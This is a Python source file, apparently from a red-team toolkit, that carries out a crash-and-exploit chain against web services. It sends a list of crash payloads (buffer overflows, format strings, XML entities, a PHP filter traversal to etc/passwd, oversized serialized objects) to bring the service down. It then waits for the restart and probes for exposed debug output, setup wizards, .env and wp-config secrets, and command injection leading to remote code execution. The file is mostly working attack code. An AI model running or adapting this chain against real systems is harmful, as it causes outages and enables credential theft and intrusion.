"""ARES Red Team - Crash Fuzzer & Restart Exploiter
Sends malformed inputs to discover process crashes, then monitors
for service restart and exploits the vulnerable startup window.

Legitimate vulnerability research — discovers bugs through fuzzing,
not intentional DoS.

For authorized penetration testing exercises only.
"""

from __future__ import annotations
import asyncio
import struct
import sys
import time
from dataclasses import dataclass, field
from typing import Callable, Optional

from tools.red.web_exploit import _http_request


@dataclass
class CrashResult:
    crashed: bool = False
    crash_payload: str = ""
    crash_endpoint: str = ""
    crash_type: str = ""  # timeout, connection_reset, 500, 502, 503
    restart_detected: bool = False
    restart_time: float = 0.0
    post_restart_vuln: str = ""
    evidence: str = ""

    def to_dict(self):
        return {k: v for k, v in self.__dict__.items() if v}


# Crash-inducing payloads — designed to trigger bugs, not flood
CRASH_PAYLOADS = [
    # Buffer overflow triggers
    ("A" * 10000, "overflow_10k"),
    ("A" * 65535, "overflow_64k"),
    ("%s" * 500, "format_string_500"),
    ("%n" * 100, "format_string_write"),
    ("%x" * 1000, "format_string_leak"),

    # Integer boundary
    ("2147483647", "int32_max"),
    ("2147483648", "int32_overflow"),
    ("-2147483649", "int32_underflow"),
    ("9" * 50, "huge_number"),
    ("0", "zero"),
    ("-1", "negative"),

    # Null/special bytes
    ("\x00", "null_byte"),
    ("\x00" * 500, "null_spray"),
    ("\xff" * 500, "xff_spray"),
    ("\x01\x02\x03\x04", "binary_junk"),

    # Malformed encoding
    ("%00%00%00%00", "encoded_nulls"),
    ("%" * 100, "percent_spray"),
    ("%zz%yy%xx", "bad_encoding"),

    # Deep recursion / regex DoS
    ("(" * 500 + ")" * 500, "paren_bomb"),
    ("{" * 500 + "}" * 500, "brace_bomb"),
    ("[" * 500 + "]" * 500, "bracket_bomb"),
    ("a]" * 50 + "!", "redos_trigger"),

    # XML/JSON bombs (small, not flooding)
    ('<?xml version="1.0"?>' + '<!DOCTYPE a [<!ENTITY a "' + 'A' * 1000 + '">]><b>&a;</b>', "xml_entity"),
    ('{"a":' * 50 + '1' + '}' * 50, "json_nest"),

    # Protocol confusion
    ("GET / HTTP/1.1\r\nHost: x\r\n\r\n", "http_in_param"),
    ("\r\n\r\n", "crlf_bomb"),
    ("AAAA" + "\r\n" * 100, "header_overflow"),

    # PHP specific
    ("php://filter/convert.base64-encode/resource=" + "../" * 100 + "etc/passwd", "php_filter_deep"),
    ("data://text/plain;base64," + "A" * 10000, "data_wrapper_large"),
    ('O:' + '9' * 20 + ':"a":0:{}', "serialize_huge_class"),
]


async def fuzz_endpoint(target: str, port: int, endpoint: str,
                          param: str = "input", use_tls: bool = False,
                          on_progress: Optional[Callable] = None) -> list[CrashResult]:
    """Send crash payloads to an endpoint and detect crashes."""
    crashes = []

    # Get baseline response
    baseline_s, baseline_b, _ = await _http_request(target, port, endpoint,
                                                     use_tls=use_tls, timeout=5)
    if baseline_s == 0:
        return crashes  # Endpoint not responding

    import urllib.parse
    sem = asyncio.Semaphore(15)  # Enough pressure to crash but not blind flooding
    service_down = False

    async def fire_payload(payload, name):
        nonlocal service_down
        if service_down:
            return None
        async with sem:
            try:
                encoded = urllib.parse.quote(payload[:2000])
                url = f"{endpoint}?{param}={encoded}"

                start = time.time()
                status, body, headers = await _http_request(target, port, url,
                                                             use_tls=use_tls, timeout=5)
                elapsed = time.time() - start

                crash = CrashResult(crash_payload=name, crash_endpoint=endpoint)

                if status == 0:
                    crash.crashed = True
                    crash.crash_type = "connection_reset"
                    crash.evidence = f"No response after {name}"
                    if on_progress:
                        on_progress(f"CRASH: {name} -> no response")
                elif status == 500:
                    crash.crashed = True
                    crash.crash_type = "500_error"
                    crash.evidence = body[:150]
                    if on_progress:
                        on_progress(f"CRASH: {name} -> HTTP 500")
                elif status == 502:
                    crash.crashed = True
                    crash.crash_type = "502_bad_gateway"
                    crash.evidence = "Backend process crashed"
                    if on_progress:
                        on_progress(f"CRASH: {name} -> HTTP 502 (backend dead)")
                elif status == 503:
                    crash.crashed = True
                    crash.crash_type = "503_unavailable"
                    crash.evidence = "Service unavailable"
                    if on_progress:
                        on_progress(f"CRASH: {name} -> HTTP 503")
                elif elapsed > 4.5:
                    crash.crash_type = "near_timeout"
                    crash.evidence = f"Response took {elapsed:.1f}s (possible hang)"

                if crash.crashed:
                    # Check if service is actually down
                    await asyncio.sleep(0.5)
                    s2, _, _ = await _http_request(target, port, endpoint,
                                                    use_tls=use_tls, timeout=2)
                    if s2 == 0:
                        service_down = True
                        if on_progress:
                            on_progress(f"Service DOWN after {name}")
                    return crash

            except Exception:
                pass
            return None

    # Fire all payloads concurrently
    tasks = [fire_payload(payload, name) for payload, name in CRASH_PAYLOADS]
    results = await asyncio.gather(*tasks)

    for r in results:
        if r and r.crashed:
            crashes.append(r)

    # If service went down, wait for restart and exploit
    if service_down:
        restart_result = await wait_and_exploit(target, port, endpoint, use_tls, on_progress)
        if restart_result and crashes:
            crashes[-1].restart_detected = restart_result.restart_detected
            crashes[-1].restart_time = restart_result.restart_time
            crashes[-1].post_restart_vuln = restart_result.post_restart_vuln

    return crashes


async def wait_and_exploit(target: str, port: int, endpoint: str,
                             use_tls: bool = False,
                             on_progress: Optional[Callable] = None,
                             max_wait: int = 60) -> Optional[CrashResult]:
    """Monitor for service restart and exploit the startup window."""
    result = CrashResult()

    if on_progress:
        on_progress(f"Monitoring for restart (max {max_wait}s)...")

    start = time.time()
    ping_interval = 0.5  # Check every 500ms

    # Phase 1: Wait for service to come back
    while time.time() - start < max_wait:
        try:
            s, b, h = await _http_request(target, port, "/",
                                           use_tls=use_tls, timeout=2)
            if s > 0:
                result.restart_detected = True
                result.restart_time = time.time() - start

                if on_progress:
                    on_progress(f"Service BACK after {result.restart_time:.1f}s!")

                # Phase 2: Immediately probe for vulnerabilities
                vulns = await probe_restart_vulns(target, port, use_tls, on_progress)
                if vulns:
                    result.post_restart_vuln = vulns
                    result.evidence = f"Post-restart vuln: {vulns}"
                break
        except Exception:
            pass

        await asyncio.sleep(ping_interval)

    if not result.restart_detected:
        if on_progress:
            on_progress(f"Service did not restart within {max_wait}s")

    return result


async def probe_restart_vulns(target: str, port: int,
                                use_tls: bool = False,
                                on_progress: Optional[Callable] = None) -> str:
    """Probe for vulnerabilities during the startup window."""
    vulns_found = []

    # Check 1: Debug mode / error details exposed
    s, b, _ = await _http_request(target, port, "/nonexistent_" + str(int(time.time())),
                                   use_tls=use_tls, timeout=3)
    if s in (404, 500) and any(w in b.lower() for w in
            ["stack trace", "debug", "traceback", "xdebug",
             "display_errors", "error_reporting"]):
        vulns_found.append("debug_mode_active")
        if on_progress:
            on_progress("Post-restart: DEBUG MODE detected!")

    # Check 2: Default pages / setup wizards
    setup_paths = ["/setup.php", "/install.php", "/setup/", "/install/",
                   "/wp-admin/install.php", "/configuration.php"]
    for path in setup_paths:
        s, b, _ = await _http_request(target, port, path,
                                       use_tls=use_tls, timeout=2)
        if s == 200 and len(b) > 50:
            vulns_found.append(f"setup_wizard:{path}")
            if on_progress:
                on_progress(f"Post-restart: Setup wizard at {path}")

    # Check 3: phpinfo exposed
    s, b, _ = await _http_request(target, port, "/phpinfo.php",
                                   use_tls=use_tls, timeout=2)
    if s == 200 and "PHP Version" in b:
        vulns_found.append("phpinfo_exposed")

    # Check 4: Default credentials on admin panels
    from tools.red.php_exploit import discover_php_endpoints, test_cmd_injection
    endpoints = await discover_php_endpoints(target, port, use_tls)
    for ep in endpoints[:5]:
        r = await test_cmd_injection(target, port, ep, use_tls)
        if r and r.rce_achieved:
            vulns_found.append(f"rce:{ep}?{r.param}={r.payload}")
            if on_progress:
                on_progress(f"Post-restart RCE: {ep}?{r.param}")
            break

    # Check 5: .env or config files now accessible
    sensitive = ["/.env", "/config.php", "/wp-config.php",
                 "/.git/config", "/database.yml"]
    for path in sensitive:
        s, b, _ = await _http_request(target, port, path,
                                       use_tls=use_tls, timeout=2)
        if s == 200 and any(w in b.lower() for w in
                ["password", "secret", "key", "token", "db_"]):
            vulns_found.append(f"config_exposed:{path}")
            if on_progress:
                on_progress(f"Post-restart: Config exposed at {path}")

    return "; ".join(vulns_found) if vulns_found else ""


async def crash_and_exploit(target: str, port: int = 80,
                              use_tls: bool = False) -> dict:
    """Full crash fuzzing + restart exploitation chain."""
    result = {
        "target": target,
        "crashes_found": 0,
        "service_crashed": False,
        "restart_detected": False,
        "restart_time": 0,
        "post_restart_vulns": "",
        "findings": [],
    }

    def progress(msg):
        sys.stderr.write(f"  \033[33m[FUZZ] {msg}\033[0m\n")
        sys.stderr.flush()

    progress(f"Starting crash fuzzer against {target}")

    # Discover endpoints
    from tools.red.php_exploit import discover_php_endpoints
    endpoints = await discover_php_endpoints(target, port, use_tls)
    if not endpoints:
        endpoints = ["/", "/index.php"]

    progress(f"Testing {len(CRASH_PAYLOADS)} crash payloads on {len(endpoints)} endpoints")

    # Fuzz each endpoint
    all_crashes = []
    params = ["input", "data", "q", "id", "page", "file", "cmd", "host",
              "domain", "name", "value", "search", "query"]

    for ep in endpoints[:5]:  # Limit to top 5 endpoints
        for param in params[:5]:  # Limit to top 5 params
            crashes = await fuzz_endpoint(target, port, ep, param, use_tls, progress)
            all_crashes.extend(crashes)
            if any(c.crashed and c.crash_type in ("connection_reset", "502_bad_gateway") for c in crashes):
                progress("Service crashed — moving to restart monitoring")
                break
        if all_crashes and all_crashes[-1].crashed:
            break

    result["crashes_found"] = len(all_crashes)
    result["findings"] = [c.to_dict() for c in all_crashes]

    for crash in all_crashes:
        if crash.restart_detected:
            result["service_crashed"] = True
            result["restart_detected"] = True
            result["restart_time"] = crash.restart_time
            result["post_restart_vulns"] = crash.post_restart_vuln
            break
        if crash.crashed:
            result["service_crashed"] = True

    progress(f"Done: {len(all_crashes)} crashes, restart={'yes' if result['restart_detected'] else 'no'}")
    return result
